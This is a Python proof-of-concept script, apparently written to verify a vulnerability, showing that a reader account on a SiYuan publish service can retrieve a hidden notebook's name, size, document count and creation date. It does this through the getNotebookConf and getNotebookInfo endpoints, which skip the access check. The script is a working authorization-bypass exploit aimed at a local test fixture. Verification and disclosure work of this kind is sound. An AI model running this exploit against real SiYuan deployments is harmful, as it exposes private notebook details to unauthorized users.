#!/usr/bin/env python3
"""SiYuan v3.7.4-alpha.1 publish service: a reader learns the name/size/dates of a notebook whose
publish access is "not visible", via /api/notebook/getNotebookConf and /api/notebook/getNotebookInfo.
usage: python3 -I proof.py http://127.0.0.1:6808 [hidden-notebook-id]
The reader cannot create notebooks, so the fixture (reader account + one published notebook + one
hidden notebook) is the one built by /srv/cell/server/setup_site.py; the hidden notebook id comes
from /tmp/hidden-notebook-id.txt (or argv[2])."""
import base64, json, sys, urllib.request, urllib.error

BASE = sys.argv[1].rstrip('/') if len(sys.argv) > 1 else 'http://127.0.0.1:6808'
USER, PW = 'reader', 'Local-test-only-0001!'
try:
    HID = sys.argv[2] if len(sys.argv) > 2 else open('/tmp/hidden-notebook-id.txt').read().strip()
except OSError:
    print('no hidden notebook id available'); sys.exit(1)

def post(path, body, auth=True):
    h = {'Content-Type': 'application/json'}
    if auth:
        h['Authorization'] = 'Basic ' + base64.b64encode(f'{USER}:{PW}'.encode()).decode()
    req = urllib.request.Request(BASE + path, data=json.dumps(body).encode(), headers=h)
    try:
        with urllib.request.urlopen(req, timeout=30) as r:
            raw = r.read()
            return r.status, (json.loads(raw) if raw.strip() else None)
    except urllib.error.HTTPError as e:
        return e.code, None

def fail(msg):
    print('FAIL:', msg); sys.exit(1)

# --- control: the permission rule holds on the listing endpoint ---
st, ls = post('/api/notebook/lsNotebooks', {})
if st != 200 or not ls or ls.get('code') != 0:
    fail(f'reader cannot list notebooks ({st})')
visible = ls['data']['notebooks']
print('control: reader sees notebooks:', [(n['id'], n['name']) for n in visible])
if any(n['id'] == HID for n in visible):
    fail('hidden notebook is listed; fixture is not as expected')
if not visible:
    fail('no published notebook visible; fixture is not as expected')
visible_names = {n['name'] for n in visible}
st, _ = post('/api/notebook/getNotebookConf', {'notebook': HID}, auth=False)
print('control: unauthenticated getNotebookConf ->', st)

# --- gap: direct notebook-id endpoints skip the publish-access check ---
leaked = {}
st, r = post('/api/notebook/getNotebookConf', {'notebook': HID})
if st == 200 and r and r.get('code') == 0 and r['data'].get('box') == HID:
    leaked['getNotebookConf'] = r['data']['name']
st, r = post('/api/notebook/getNotebookInfo', {'notebook': HID})
if st == 200 and r and r.get('code') == 0 and r['data']['boxInfo'].get('id') == HID:
    bi = r['data']['boxInfo']
    leaked['getNotebookInfo'] = f"{bi['name']} (docCount={bi['docCount']}, size={bi['size']}, ctime={bi['hCtime']})"

for ep, v in leaked.items():
    print(f'gap: reader via {ep} learns hidden notebook: {v}')
names = {v.split(' (docCount')[0] for v in leaked.values()}
if leaked and all(n and n not in visible_names for n in names):
    print('PROOF: OK'); sys.exit(0)
fail('hidden notebook metadata not disclosed')
